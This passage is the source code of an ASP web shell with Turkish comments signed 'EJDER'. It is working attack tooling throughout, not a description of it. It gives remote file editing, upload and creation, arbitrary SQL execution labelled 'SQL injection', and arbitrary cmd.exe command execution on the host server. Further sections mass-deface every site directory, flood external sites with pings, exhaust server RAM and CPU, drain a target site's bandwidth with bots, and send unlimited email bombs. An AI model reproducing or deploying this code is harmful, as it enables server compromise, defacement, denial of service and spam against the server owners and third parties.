response.Write "<br><font color=yellow>Kaynak : </font>"&file&"<br><font color=yellow>Hedef : </font>"&folder&"\"
response.Write "<br><br>by Ejder</center>"
Call Hata

CASE 9 ' Dosya ini grntle by EJDER
on error resume next
Response.Write "<center><b><font color=orange>"&path&"</font></b></center><br>"
Response.Write "<table class=""kbrtm"" width=100% ><tr><td>"
set f = FSO.OpenTextFile(file,1)
Response.Write "<font size=3><pre>"&Server.HTMLEncode(f.readAll)&"</pre></font>"
Response.Write "</td></tr></table>"
nolist = True
if err<>62 then Hata
if err.number=62 then 
Response.Write "<script language=javascript>alert('Bu Dosya Okunamyor\nSistem dosyas olabilir')</script>"
nolist = False
end if

CASE 10 ' ASP txt php .. gibi dosyalar Editlemek iin POSt ksm by EJDER 
on error resume next
set f = FSO.OpenTextFile(file,1)
response.Write "<center><form action='"&FilePath&"?Time="&time&"&konum="&FolderPath&"' method=""post""><table class=""kbrtm""><tr><td align=""center"">"
Response.Write "<input type=hidden name=""mode"" value='11'>"
Response.Write "<input type=hidden name=file value="&file&">"
Response.Write "<br><br><input type=submit value="" .. ::   Kaydet  :: ..  ""><br><br></td></tr><tr><td align=""center"">"
Response.Write "<textarea name=""islem"" style='width:90%;height:350;'>"
Response.Write server.HTMLEncode(f.readAll)
Response.Write "</textarea></td></tr></table></form></center>"
Call Hata
nolist = True

CASE 11 ' Editleme olay gerekleiyorr by EJDER
on error resume next
set saveTextFile = FSO.OpenTextFile(file,2,true,false)
Call Hata
saveTextFile.Write(islem)
saveTextFile.close
if err<>0 then
olmadi("Editlenemedii")
else
oldu("Editlendi")
end if

CASE 12 ' Resim Dosyasn Grntlee  by EJDER
on error resume next
Response.Write "<br><center><img ALT=""SaVSaK.CoM by EJDER =) "" src='"&file&"'></center><br><br>"
Call Hata
nolist = True

CASE 13 ' SQL iin TAblolar Listeleme by EJDER
Response.Write "<center><b><font size=3>Tablolar</font></br><br>"
Set objConn = Server.CreateObject("ADODB.Connection")
Set objADOX = Server.CreateObject("ADOX.Catalog")
objConn.Provider = "Microsoft.Jet.Oledb.4.0"
objConn.ConnectionString = file
objConn.Open
objADOX.ActiveConnection = objConn

response.write "<table class=""kbrtm"">"
For Each table in objADOX.Tables
    If table.Type = "TABLE" Then
        Response.Write "<tr><td><font face=wingdings size=5>4</font> <a href='"&FilePath&"?mode=14&file="&file&"&table="&table.Name&"&konum="&FolderPath&"&time="&time&"'>"&table.Name&"</a></td></tr>"
    End If
Next
response.write "</table>"
response.write "</center>"
Call Hata
nolist = True

CASE 14 ' TAblo ierii grntleme by EJDER
Call SQL_menu_by_Ejder
Call SQL_by_EJDER(file,table)
nolist = True

CASE 15 ' SQL kod yerletirme olay by EJDER
if islem = "select" then inject = inject1
if islem = "delete" then inject = inject2
if islem = "insert" then inject = inject3
if islem = "update" then inject = inject4
if islem = "diger" then inject = inject5
SQL_menu_by_Ejder
response.write "<br><center>Db Yeri : <font color=#C6FCBE>"&file&"</font></center>"
response.write "<br><center>Sql komut : <font color=#C6FCBE>"&inject&"</font></center><br>"
if islem = "select" then
	if not ejdersql = "" then
		Call MSSQL_by_EJDER(ejdersql,inject)
	else
		Call SQL_by_EJDER(file,inject)
	end if
else
on error resume next
if ejdersql = "" then
	Set objConn = Server.CreateObject("ADODB.Connection")
	Set objRcs = Server.CreateObject("ADODB.RecordSet")
	objConn.Provider = "Microsoft.Jet.Oledb.4.0"
	objConn.ConnectionString = file
	objConn.Open
else
	Set objConn = Server.CreateObject("ADODB.Connection")
	Set objRcs = Server.CreateObject("ADODB.RecordSet")
	objConn.Open ejdersql
end if

if err <> 0 then
	response.write "<br><br><center> <font color=#FE7A84> <font face=Wingdings size=5>N</font> DataBase ile Balantnz SalanaMAd !!! by EJDER :( <font color=#FE7A84> <font face=Wingdings size=5>N</font> </font> </center><br><br>"
else
	on error resume next
	objRcs.Open inject,objConn, adOpenKeyset , , adCmdText
	if err <> 0 then
		Call olmadi("<br>SQL njection Komutunuzda HATA var. Bilmiyorsan Kullanma<br><br>")
	else
		Call oldu("<br> SQL njection Baaryla GErekletii.<br><br>")
	end if
end if
objRcs.close
objConn.close
end if
nolist = True

CASE 16 ' Dosya ADI deitirme Formu by EJDER
on error resume next
response.write "<table width=""100%"">"
response.write "<tr valign=""top""><td colspan=""2"" align=""center"">"
response.write "<form name=""dosyanameedit"" action='"&FilePath&"' type=""post"">"
response.write "<table cellpadding=""1"" cellspacing=""1"" bgcolor=""#5d5d5d"" width=""100%"" class=""kbrtm"" >"
tablo30(" <b>Dosya AD deitirme MErkezi</b>")
tablo30("Ad :  <font color=#C6FCBE>"&islem&"</font> <br> Yeri :  <font color=#C6FCBE>"&file&"</font>")
response.write "<input type=""hidden"" value=""17"" name=""mode""><input type=""hidden"" value="&file&" name=""file""><input type=""hidden"" value="&FolderPath&" name=""konum""><input type=""hidden"" value="&time&" name=""Time""> " 
tablo12("<b>Dosyann Yeni Ad:  </b> &nbsp;<input  size=""30"" type=""text"" name=""islem"" value="&islem&">")
tablo12("<br><input value="" Gnder "" type=""Submit"">")
response.write "</form></table></td></tr></table><br>"
Call Hata

CASE 17 ' Dosya Ad deitirme Olay gerekleiyor by E_JDER
on error resume next
Set fileObject = fso.GetFile(file) 
fileObject.Name = islem 
if err <> 0 then
	Call olmadi("<br>DOsya Ad deieMEdii<br><br>")
else
	Call oldu("<br>Dosya Ad deiti<br><br>")
end if
Set fileObject = Nothing 
Call Hata

CASE 18 ' MAss Defeced Merkezi by EJDER
on error resume next
response.write "<table width=""100%"" class=""kbrtm""><tr valign=""top""><td colspan=""2"" align=""center"">"
response.write "<form name=""massattack"" action='"&FilePath&"?mode=19' method='post'>"
response.write "<table cellpadding=""1"" cellspacing=""1"" bgcolor=""#5d5d5d"" width=""100%"" class=""kbrtm"">"
tablo30(" <b>MASS Defaced Merkezi</b>")
tablo30("...... :::::  ndex KOD unu Aaya Yaz / Yaptr   ::::: ......")
tablo30("<br><b>Konum : </b><input style=""color=#C6FCBE"" size=""60"" name=""masskonum"" value='"&konum&"' type=""text""><br><br>")
response.write "<input type=""hidden"" value=""19"" name=""massmode""><input type=""hidden"" value="&time&" name=""Time""> " 
tablo12O("<textarea  style=""width:500px; height:250px"" name=""massfile""></textarea>")
tablo12O(" <input type=""radio"" value=""brute"" name=""massislem"" checked> Brute  -   <input value=""single"" type=""radio"" name=""massislem"" > Single   -   <input value=""ozel"" type=""radio"" name=""massislem"" > Private <input name=""massinject1"" value=""z.html"" type=""text"" size=15>  &nbsp;&nbsp; <input value=""ok"" type=checkbox name=""masshash3"" >Eklenti <input size=15 name=""masshash2"" value=""httpdocs\"" type=""text"">")
tablo12O("<input name=""masshash9"" value=""copy"" type=radio checked> Kopyalayarak  -  <input name=""masshash9"" value=""yarat"" type=radio> Oluturarak")
tablo12O("<input value="" Havayaa Uurr "" type=""Submit"">")
yazsol("<font color=#C6FCBE><b>Brute : </b>Belirtilen Dizinin ALtndaki; Tm Dizinlere ve onlarnda ALt Dizinleri ndex BAsar. </font>")
yazsol("<font color=#C6FCBE><b>Single : </b>Belirtilen Dizinin ALtndaki; Alt Dizinlere ndex BAsar. </font>")
yazsol("<font color=#C6FCBE><b>Private : </b>Belirtilen Dizinin ALtndaki; Alt Dizinlere stediiniz simle ndex BAsar. </font> ")
yazsol("<font color=#C6FCBE><b>Eklenti : </b>BRUTE & Single ile kullanlr. Permsion var ise bunu semenize ayarlamanza gerek yok. Eer site isimlerini listeleytebiliyor, ve iine girremiyor fakat klasr atlayarak girebiliyorsanz. o zaman bunu sein ve bulunan klasrrden sonrakine gidip oraya index leri atar. Mesela ; '..site\savsak_com', '..\site\haber_com' .. gibi siteelr listeli. bunlarn ilerine giridinizde grntlkeme yetkinzi yok . Ama eer '..\site\savsak_com\www\' yapnca girebiliyorsnaz. PERMSON ama yntemidir. bylece Eklenti yerine 'www' yazarak ve seerekden. tm sitelere o klasr iine girme yetkisini salayp, index braktrrrz. </font> ")
yazsol("<font color=#C6FCBE><b>Kopyalayarak : </b>FSO dizinine bir TXT yazar. Sonra onu Tm  klasrlere KOpyalayarak ilem yapar. Eer FSO dizininde yazma yok ise, ilem gereklemez. TM MASS lar byledir. </font> ")
yazsol("<font color=#C6FCBE><b>Yaratarak : </b>Direk index kodunuzu, Klaslerde OLUTURARAk MASS yapar. BU EJder &  SaVSaK.CoM FARk ile. 1-2 defa bama geldi=) o yzden bu zelleii ekledim.</font> ")
yazsol("<font color=#FE7A84><b>NOT : </b>Brute & Single da 9 eit index basar, Private da stdiiniz simle 1 tane atar ;) </font>")
response.write "</table></td></form></tr></table><br>"
Call Hata

CASE 19 ' MAss Attack leniyor. Eer ndex yok ise, Hata ve FOrm sunuyor, aksi halde MASS yapyor. 
konum = request.form("masskonum")
filee = request.form("massfile")
islem = request.form("massislem")
hash9 = request.form("masshash9")
hash2 = request.form("masshash2")
hash3 = request.form("masshash3")
inject1 = request.form("massinject1")

'filee = filee&"<center><br><br><font color=green><b>HAcked by EJDER ;)</b></font><br></center>"
inject7 = filee
if hash9 = "copy" then
on error resume next
a=Left(replace(Request.ServerVariables("PATH_TRANSLATED"),"/","\"),InStrRev(replace(Request.ServerVariables("PATH_TRANSLATED"),"/","\"),"\"))
Set hackindex = FSO.CreateTextFile(a&"\ejder.txt", True)
hackindex.write filee
if err <> 0 then
response.write "<center><br><font color=#FE7A84> <font face=Wingdings size=5>N</font> Bulunduun Dizinde Yazma YEtin yok. Bu yzden ndex Sayfas oluturulamad. <font face=Wingdings size=5>N</font> <br><br>  <font face=Wingdings size=5>N</font>  Eer ki Server iine bir Tane index ykler ve aadaki yere tam link ini yazarsan, O zaman MASS Defaced balyacaktr. <font face=Wingdings size=5>N</font> <br><br><br></center>"
response.write "<table width=""100%"">"
response.write "<tr class=""kbrtm"" valign=""top""><td colspan=""2"" align=""center"">"
response.write "<form name=""dizincopypaste"" action='"&FilePath&"' type=""post"">"
response.write "<table cellpadding=""1"" cellspacing=""1"" bgcolor=""#5d5d5d"" width=""100%"">"
response.write "<input type=""hidden"" name='islem' value='"&islem&"'><input type=""hidden"" name='inject1' value='"&inject1&"'><input type=""hidden"" name='file' value='"&file&"'><input type=""hidden"" name='Time' value='"&time&"'><input type=""hidden"" name='mode' value='20'><input type=""hidden"" name='konum' value='"&konum&"'>"
Call tablo30("<b>ndex in Server daki kendi ndex inin YErini Gster. </b>")
Call tablo30("&nbsp;")
Call tablo12("<input  size=""80"" type=""text"" name=""hacked"" style='color=#C6FCBE' value='"&FolderPath&"&/index.html'>")
Call tablo12("<br><input value="" OK tamamdr. ndex imi setim.  "" type=""Submit"">")
response.write "</form></table></td></tr></table><br>"
else
set hacking = nothing
hacked = a&"\ejder.txt"
hash6 = konum
Call MassAttack2(konum,filee,hash2)
Call MassAttack(hash6,filee,hash2)
response.write "<table width=""100%""><tr><td class=""kbrtm"" align=""center""><b> ..... ::::  Bitttiiii  :::: ..... </b></td></tr></table> "
response.write "<table width=""100%""><tr><td class=""kbrtm"" align=""center""><br><br><b>by EJDER ;)</b><br><br> </td></tr></table> "
Response.Write "<script language=javascript>alert('Mass Defaced Tamamaland... ')</script>"
end if
else  if hash9 = "yarat" then
hash6 = konum
Call MassAttack2(konum,filee,hash2)
Call MassAttack(hash6,filee,hash2)
response.write "<table width=""100%""><tr><td class=""kbrtm"" align=""center""><b> ..... ::::  Bitttiiii  :::: ..... </b></td></tr></table> "
response.write "<table width=""100%""><tr><td class=""kbrtm"" align=""center""><br><br><b>by EJDER ;)</b><br><br> </td></tr></table> "
Response.Write "<script language=javascript>alert('Mass Defaced Tamamaland...1 ')</script>"
end if 
end if
Call Hata

CASE 20 ' Hata sonucu, dzeltme yapld ise, burdan MAss dewaam ediyor.
on error resume next
Set cloner2 = fso.GetFile(hacked)
if err <> 0 then
response.write "<br><br><br><br><center> <font color=#FE7A84> <font face=Wingdings size=5>N</font> ndex Bulunamad. KOnumunu veridin ndex yada Dosya BULUNAMADI. Mass Durdurudu !!!  <font color=#FE7A84> <font face=Wingdings size=5>N</font> </font> </center><br><br><br><br>"
set cloner2 = nothing
else
set cloner2 = nothing
file="EJDER"
hash6 = konum
Call MassAttack2(konum,file,hash2)
Call MassAttack(hash6,file,hash2)
response.write "<table width=""100%""><tr><td class=""kbrtm"" align=""center""><b> ..... ::::  Bitttiiii  :::: ..... </b></td></tr></table> "
response.write "<table width=""100%""><tr><td class=""kbrtm"" align=""center""><br><br><b>by EJDER ;)</b><br><br> </td></tr></table> "
Response.Write "<script language=javascript>alert('Mass Defaced Tamamaland...2 ')</script>"
end if
Call Hata

CASE 21 ' MASS tester formu by EJDER
on error resume next
response.write "<table width=""100%"" class=""kbrtm"">"
response.write "<tr valign=""top""><td colspan=""2"" align=""center"">"
response.write "<form name=""masstester"" action='"&FilePath&"' type=""post"">"
response.write "<table cellpadding=""1"" cellspacing=""1"" bgcolor=""#5d5d5d"" width=""100%"" class=""kbrtm"">"
tablo30(" <b>MASS Permision Tester</b>")
tablo30("...... :::::  zinleri Kontrol Eder   ::::: ......")
tablo30("<br><b>Konum : </b><input style=""color=#C6FCBE"" size=""60"" name=""konum"" value='"&konum&"' type=""text""><br><br>")
response.write "<input type=""hidden"" value=""22"" name=""mode""><input type=""hidden"" value="&time&" name=""Time""> " 
tablo12O("<br><input value="" Teste Balaaaa... =) by EJDER "" type=""Submit""><br><br>")
tablo12("&nbsp;")
response.write "<tr bgcolor=""#121212""><td class=""kbrtm"" align=""left"" width=""100%""  ><font color=#C6FCBE><b>NOT : </b>Bununla, Alt klasrlerde Permision varm yok mu ,Onu kontrol eder ve Listeler... </font>  <font color=#C6FCBE face=Wingdings size=5>N</font></td></tr>"
response.write "</form></table></td></tr></table><br>"
Call Hata

CASE 22 ' MASS TEster ileme grntleme by EJDER
Call Tester(konum)
response.write "<table width=""100%""><tr><td class=""kbrtm"" align=""center""><b> ..... ::::  Bitttiiii  :::: ..... </b></td></tr></table> "
response.write "<table width=""100%""><tr><td class=""kbrtm"" align=""center""><br><br><b>by EJDER ;)</b><br><br> </td></tr></table> "
Response.Write "<script language=javascript>alert('Yetki Kontrolu tamamaland... ')</script>"
Call Hata

CASE 23 ' arama bulma- en gzel zelii time out olmamas bulduunu yazmasdr =) by EJDER eseridir. 
response.write  "<br><center>"
i=0
Call arama(konum)
response.write  "</center><br>"
Response.Write "<script language=javascript>alert('"&i&" Kayt Bulundu .... ')</script>"
nolist = True
Call Hata

CASE 24 ' Klasr ilermleri iin Upload - Dosya ayarat - klasr yarat FORM lar by Ejder
on error resume next  
response.write "<table bgcolor=#000000 width=""100%"" ><tr><td>"
response.write "<center><table width=""100%""><tr><td class=""kbrtm"" align=""center""> Upload Merkezi  </td></tr><tr><td align=""center"" class=""kbrtm"">"
response.write "<form name=frmUpload method=post enctype=""multipart/form-data"" action='"&FilePath&"?mode=25&Time="&time&"&Path="&konum&"' ID=""Form1"">"
response.write "<input type=hidden name=folder value='"&konum&"' ID=""Hidden1"">"
response.write "Max: <input type=text name=max value=5 size=5 ID=""Text1""> <input type=button value=""Ayarla"" onclick=setid() ID=""Button1"" NAME=""Button1"">"
response.write "<table ID=""Table1"">"
response.write "<tr>"
response.write "<td id=upid>"
response.write "</td>"
response.write "</tr>"
response.write "</table>"
response.write "<input type=submit value="" ... ::  Upload  :: ... "" ID=""Submit1"" NAME=""Submit1"">"
response.write "</form>"
response.write "<script>"
response.write "setid();"
response.write "function setid() {"
response.write "    str='';"
response.write "    if (frmUpload.max.value<=0) frmUpload.max.value=1;"
response.write "    for (i=1; i<=frmUpload.max.value; i++) str+='File '+i+': <input size=30 type=file name=file'+i+'><br>';"
response.write "    upid.innerHTML=str+'<br>';"
response.write "}"
response.write "</script>"
response.write "</td></tr></table></center>"
response.write "<br><center><table align=""center"" width=""100%"" class=""kbrtm""><form name=""dosycrete"" action='"&FilePath&"?mode=26&konum="&konum&"&Time="&time&"' method=""post""><tr><td align=""center"">Klasr Olutur : <input name=""file"" value=""Ejder"" type=""text""> <input name=""git"" value="" Olutur "" type=""Submit""></td></tr></table></form></center>"
response.write "<center><table align=""center"" width=""100%"" class=""kbrtm""><form name=""filemaker"" action='"&FilePath&"?mode=27&konum="&konum&"&Time="&time&"' method=""post""><tr><td align=""center"">Dosya Ad : <input name=""file"" value=""ejder.asp"" type=""text""></td></tr><tr align=""center""><td><textarea style='width:100%;height:100;' name=""islem""></textarea></td></tr> <tr align=""center""><td><input name=""git"" value=""..:: Olutur ::.."" type=""Submit""></td></tr></table></form></center>"
response.write "</td></tr></table>"
Call Hata

CASE 25 ' Upload ilemi by E_JDER
Upload()

CASE 26 ' Klasr yarat by EJDER
response.write "<br><br><br><br><table bgcolor=#000000 width=""100%"" ><tr><td class=""kbrtm"" align=""center"">"
if FSO.FolderExists(konum&"\"&file) = True then
response.write "<center> <font color=#FE7A84> <font  face=Wingdings size=5>N</font> Byle Bir Klasr ZATEN VAr !!!! <font color=#FE7A84> <font  face=Wingdings size=5>N</font> </font> </center>"
else
on error resume next
FSO.CreateFolder(konum&"\"&file)
if err <> 0 then
olmadi("Klasr Oluturulamad")
else 
oldu("Klasr Oluturuldu")
end if
end if
response.write "</td></tr></table>"
Call hata

CASE 27 ' Dosya yarat by EJDER
response.write "<br><br><br><br><table bgcolor=#000000 width=""100%"" ><tr><td class=""kbrtm"" align=""center"">"
on error resume next
Set MyFile = FSO.CreateTextFile(konum&"\"&file, True)
MyFile.write islem
if err <> 0 then
olmadi("Dosya Oluturulamad")
else 
oldu("Dosya Oluturuldu")
end if
response.write "</td></tr></table>"
MyFile.close()
Call hata

CASE 28 ' CMD Formu ve ilem yeri  by EJDER
if cmdkod="" then cmdkod="ipconfig"
response.write "<center><table align=""center"" width=""100%"" class=""kbrtm""><tr><td>"
response.write "<form name=""commmanderbyejder"" method=""Post"" action='"&FilePath&"?mode=28&konum="&konum&"'> <b>CMD Komut Listele : </b><input style='color=#DAFDD0' name=""cmdkod"" size='57' value='"&cmdkod&"' type='text'><input name='"&konum&"' value='"&konum&"' type='hidden'><input name='"&mode&"' value=""28"" type='hidden'><input name='"&file&"' value=""a"" type='hidden'><input value="".:Grntle:."" type='Submit'> "
response.write "</td></tr></form></table></center>"
response.write "<center><table align=""center"" width=""100%"" class=""kbrtm""><tr><td>"
response.write "<textarea style='color=#DAFDD0;width:100%;height:320;'>"
response.write server.createobject("wscript.shell").exec("cmd.exe /c"&cmdkod).stdout.readall
response.write "</textarea>"
response.write "</td></tr></form><form name=""commmanderbyejder2"" method=""Post"" action='"&FilePath&"?mode=28&konum="&konum&"'><tr><td><b>CMD Komut altr: </b><input style='color=#DAFDD0' name=""inject4"" size='57' value='"&inject4&"' type='text'><input name='inject5' value='ejder' type='hidden'><input value="" .: altr :. "" type='Submit'></td></tr>"
if inject5 = "ejder" then
on error resume next
tablo12("Komut altrld. ")
end if
response.write "</form></table></center>"
response.write "<br><center><table align=""center"" width=""100%"" class=""kbrtm"">"
tablo12L("<font color=#FE7A84><b>NOT : </b> CMD komutlar tamamen , Server zerinde almaktadr. Siz burda yazacanz komut orda alp, size geri dnecektir.")
tablo12L("<font color=#FE7A84><b>NOT : </b> <b>CMD Komut Listele</b> olay, >dir, >netstat, >ping gibi geri DOS da geri bilgi dndren komutlar kullanlr. AMA eer program altmrka, traojan yada Notepad gibi fonksiyonal ve applicaitonl programlar, komutlarda <b>CMD komut altr</b>dan Uygulamanz gerekir.Aksi halde Sistem ksa sreli kitlenme yaanr. CEvap alnamayabilinir.GEreinden fazla altrm yaparsnz , lemcide Sizin Usernzn <b>RAM + CPU </b>kullnm anormal artacaktr. </font>  <font color=#FE7A84 face=Wingdings size=5>N</font>")
yazorta("<a href='"&FilePath&"?mode=29&konum="&konu&"&Time="&time&"' onclick=""cmdhelp(this.href);return false;"">-->>  Kullanlabilir CMD komutlarndan BAzlar   <<-- </a>")
response.write "<table align=""center"" width=""100%"" class=""kbrtm""><tr><td align='center'><b>by EJDER</b></td></tr></td></tr></table></center>"


CASE 29 ' CMD aklama ksm HELPER by EJDER
response.write "<center>"
yazsol("<b>Attrib</b>: Attrib komutu dosyalara belli zellikleri verir veya kaldrr. c:\>attrib +r +a +s +h yazp enter tuuna basarsak.(help iin : <b> ' attrib /?  ' </b>)")
yazsol("<b>Copy - xcopy</b> : Copy ve xcopy komutu ile istenilen dosya yada dosyalarn baka yerlere kopyalanmas ilemi gerekletirilir. Bilgi iin bunu yazn :' <b>copy /? '</b>")
yazsol("<b>Net use</b> : Pc nin Paylam, Hesaplar, ayarlar, kullanclar... gibi zellliklere ulaabileceimiz ve deitirebileceimiz bir komut <b>NET</b> . Yarm dosyas iin -> <b> net help </b> yazmanz yeterlidir.")
yazsol("<b>Netstat</b> : PC deki ak portlar, ve dilediiniz port u dinleyebilirsiniz. <b>Netstat -a -b -e -n -o -r -s -v</b> gibi parametreler alr.")
yazsol("<b>Tracert</b> : Site, Ip, server n nerde olduunu tracert yapar. <b>tracert [-d] [-h maximum_hops] [-j host-list] [-w timeout] target_name</b> ")
yazsol("<b>IPCONFIG</b> : Server , PC nin IP bilgileirni, network bilgileirni veriyor. kulnm iin - > <b>ipconfig help</b>  yazn yeterldir ")
yazorta("<b>by EJDER</b>")
response.write "</center>"

CASE 30 ' PiNGer BY EJDER - Server zerinden snrsz ping saldrrs. =) ehehe by EJDER
if not file = "1" then
response.write "<center><table align=""center"" width=""100%""><tr><td><form action='"&FilePath&"?mode=30&file=1&konum="&konum&"' method='post' name='pingerbye_jder'>"
yazsol(" Site Ad : <input style='color=#DAFDD0' name='url' value='sitead.com' type='text' size=30> (rnek: google.com) ")
yazsol(" Ping Says : <input style='color=#DAFDD0' name='inject1' value='20' type='text' size=20> (rnek: 20) ")
yazsol(" Ping TimeOut Sresi : <input style='color=#DAFDD0' name='islem' value='750' type='text' size=20> milisaniye (rnek:750) ")
yazsol(" Paket Boyutu : <input style='color=#DAFDD0' name='size' value='32' type='text' size=20> byte (32) ")
response.write "<br><table align=""center"" width=""100%"" class=""kbrtm""><tr><td align='center'> <input name='bombalaEjder' value=' .::  Bombala  ::. ' type='Submit' > </td></tr></table>"
response.write "</form></td></tr></table>"
yazsoll("  <font color=#C6FCBE> Not: Bunu kullanrken gireceiniz Paket boyutu nemlidir. Mmknce ar byk paket girmeyin, nk server yada site nereye saldrryorsanz, byk paketleri filtreler ve cevap vermezler. O yzden srekli TmeOUT yazar. o yzden yaa Bo brakn yada 500 gibi normal bir seviye sein.  <font color=#C6FCBE> <font face=Wingdings size=5>N</font> </font>  ")
yazsoll("<font color=#C6FCBE> Not: PNG saysn 98 dediniz mesela, Sistem bunu 10 hamlede yapacaktr. 10 arl gnderektir. vede sreklisayfa kendini yenileyip, 98 olana kadar 10 ar 10 ar ping ee dewam edecektir. Burda TMEout OLMA gibi sorunumuz yok. 100000 deseniz bile, o bitne kadar gece gndze ping ekebilien sistem gelitirdim. Korkmadan, vede gece ak brakarak snrsz pingler ekebilirisniz.  <font color=#C6FCBE> <font face=Wingdings size=5>N</font></font> ")
yazsoll(" <font color=#FE7A84> Not: savsak, com.tr, gov.tr uzantl sitelere kar koruma aldm. Ping Attaker bu sitelere kar alttlamaz, ve altrlsa bile Ping atmaz, size Uyar verir. Trk Siteleri Koruma ilk hedefimizdir. Trk Trk  Vurmaz. by EJDER <font color=#C6FCBE> <font face=Wingdings size=5>N</font></font> ")
yazsoll("<font color=#C6FCBE> <b>Ping Attack Ejder</b> tarafndan yazlm olup, biraz hayal gc, biraz aba azimle, u an kulandnz FSO yuda yazan olarak, bundaki amacm Server n ,sitenin kaynaklarn smrmek vede onun zerinden onun kaynaklarn kullanrak baka yerlerede zarar , saldr yapam gdenmitir. BUndada BUnlaa baladm. <b>TM haklar EJDER e aittir.</b> <font color=#C6FCBE> <font color=#C6FCBE> <font face=Wingdings size=5>N</font></font>  ")
else
if inject1 = "" then inject1 = 0
if count = "" then count = 0
if CInt(inject1) > CInt(count) + 10 then
	Call Ping_Bomb_Ejder(url,10,islem,size)
	count = count + 10
	inject2 = ""&FilePath&"?file=1&mode=30&url="&url&"&size="&size&"&count="&count&"&inject1="&inject1&"&islem="&islem&""
	response.write "<META http-equiv=refresh content=2;URL='"&inject2&"'>"
	response.write "<br><table align=""center"" width=""100%"" class=""kbrtm""><tr><td align=""center"" > <b>"&count&"/"&inject1&"</b> tane Ping ekildi. </td></tr></table>"
else if CInt(inject1) > CInt(count) then
	Call Ping_Bomb_Ejder(url,CInt(inject1) mod 11,islem,size)
	count = count + (CInt(inject1) mod 11)
	yazortaa(" <b>"&count&"/"&inject1&"</b> tane Ping ekildi... ")	
	yazortaa(" Pinger Attack by Ejder 1.0 ilemini tamamlad...  ")
else 
	yazortaa(" <b>"&count&"/"&inject1&"</b> tane Ping ekildi... ")	
	yazortaa(" Pinger Attack by Ejder 1.0 ilemini tamamlad...  ")
end if
end if
end if

CASE 31 ' Server RAM & CPU Saldrs
cmdd = array("C:\WINDOWS\System32\mspaint.exe","C:\Program Files\Internet Explorer\iexplore.exe","C:\WINDOWS\system32\notepad.exe")
if islem = "1" then
on error resume next
response.write server.createobject("wscript.shell").exec("cmd.exe /c"&cmdd(0))
else if islem = "2" then
on error resume next
response.write server.createobject("wscript.shell").exec("cmd.exe /c"&cmdd(1))
else if islem = "3" then
on error resume next
response.write server.createobject("wscript.shell").exec("cmd.exe /c"&cmdd(2))
else
if not file = "1" then
response.write "<center><table align=""center"" width=""100%""><tr><td>"
yazorta("<b> RAM & CPU FUcker for SERVER by EJDER =) 1.0 </b>")
response.write "<table align=""center"" width=""100%"" class=""kbrtm""><tr><td><font color=#C6FCBE>  Server n CPu ve RAm kaynaklarn 1 dk iinde tketebilen bir Ejder eseridir. Bununla sadece, 3 tr program srekli alr ve kapatlmaz(Paint, Notepad, Explorer) Server en fazla 1 dk iinde Ram&Cpu sorunu ve kitlenmeler, cevap vermemeler, hatat resetlenme ilede sonulanabilir.</font></td></tr></table>"
yazorta(" <a href='"&FilePath&"?mode=31&file=1'>..::  RAM & CPU Attacker  ALITIR .. by EJDER  ::..</a> ")
response.write "</td></tr></table></center>"
else
Call Ram_Cpu
end if
end if
end if
end if

CASE 32 ' Ste kaynak Smrc by EJDER =)
if not islem = "1" then
response.write "<center><table align=""center"" width=""100%""><tr><td>"
yazorta("<b> Ste Kaynak Smc 1.0 by EJDER </b>")
response.write "<table align=""center"" width=""100%"" class=""kbrtm""><tr><td><form name=""sitefuckerbyEjder"" method='post' action='"&FilePath&"?mode=32'>Site Adresi : <input name='url' value='http://www.siteadi.com' style='color=#C6FCBE' size=55 type='text'></td></tr><tr><td> Robot Says : <input name='file' style='color=#C6FCBE' type='text' value='50' size=30> <input name='islem' type='hidden' value='1'><input name='gooo' value=' ..:: Smr ::..' type='Submit'></td></tr></form></table>"
yazsol("Belirttiiz kadar Robot kadar balanr ve siteyi smrr. Ayrca Saldr srekli kendini gceller, yeniler. Sonsuzdur. =) Robot u Balantnza gre ayarlayn. Mesela; Robot u 50 yaparsanz.O sayfa iinde 50 tane ayn anda alacak site ve indirecektir siteleri. ve o srada srekli siz, dosya indiroyr geii olarak. VE bu olay her 30 snde gncelleniyor Otomatik. Birkez altr mr boyu kapatmazsan penceryi alr bir MAkina.")
yazsol("Site kodlarn, BAndwith ini ve ASP kitlenmesi yada SQL smrmede, ressim, text smrmede Stne yoktur..")
yazorta("Tm haklar Sakldr by EJDER =)")
response.write "</td></tr></table></center>"
else
on error resume next
yazorta("<b> Ste Kaynak Smc 1.0 by EJDER =) 1.0 </b>")
yazorta("Smrme MEkanizmas Devrede...")
yazsol("Durdurmak iin Pencereyi kapat. "&file&" Kadar balanp 30 sn da gnceliyor saldry...")
yazorta("<b>by EJDER</b>")
Call Somurgen(file,url)
yazorta(" 20 SN sonra yenileniyor... by EJDER =) ")
response.write "<META http-equiv=refresh content=20;URL='"&FilePath&"?mode=32&islem=1&url="&url&"&file="&file&"'>"
end if

CASE 33 ' Mail BOMber by EJDER :) Tm Kodlarn FSO nun HAklar E_J_D_E_R e aittir. Snrsz Mail atma imkan sunuyorum size. Kyam unutmayn...
if not islem = "1" then
response.write "<center><table align=""center"" width=""100%""><tr><td>"
yazorta("<b> Mail Bomber 1.1 by EJDER </b>")
response.write "<table align=""center"" width=""100%"" class=""kbrtm""><tr><td><form name=""mailbomberbyE_j_der"" method='post' action='"&FilePath&"?mode=33'>Mail Adresi : <input name='file' value='deneme@hotmail.com' style='color=#C6FCBE' size=55 type='text'></td></tr><tr><td> Bomb Says : <input name='count' style='color=#C6FCBE' type='text' value='50' size=22> <input name='islem' type='hidden' value='1'><input name='gooo' value=' ..:: Bommbala ::..' type='Submit'></td></tr></form></table>"
yazsol("Snrsz Mail Bomb. Cdonts & Cydos Destekler. %100 inbox. SaVSaK.CoM , Com.TR, GOV.TR maillerine Bomb yapamazsnz.")
yazorta("Tm haklar Sakldr by EJDER =)")
response.write "</td></tr></table></center>"
else
on error resume next
if MailKorumasi(file) = 0 then
	if inject1 = "" then inject1 = 0
	if CInt(inject1) + 9 < CInt(count) then
		for j=0 to 10
			Call MailBomber_by_Ejder(file)
		next
		inject1 = inject1 + 10
		response.write "<META http-equiv=refresh content=1;URL='"&FilePath&"?mode=33&islem=1&file="&file&"&count="&count&"&inject1="&inject1&"'>"
		response.write "<br><table align=""center"" width=""100%"" class=""kbrtm""><tr><td align=""center"" > <b>"&inject1&"/"&count&"</b> tane Mail Gnderildi... </td></tr></table>"		
	else if CInt(inject1)  < CInt(count) then
		for j=0 to (count mod 10)
			Call MailBomber_by_Ejder(file)
		next
		inject1 = inject1 + (count mod 10)
		yazortaa(" <b>"&inject1&"/"&count&"</b> tane Mail Gnderildi... ")	
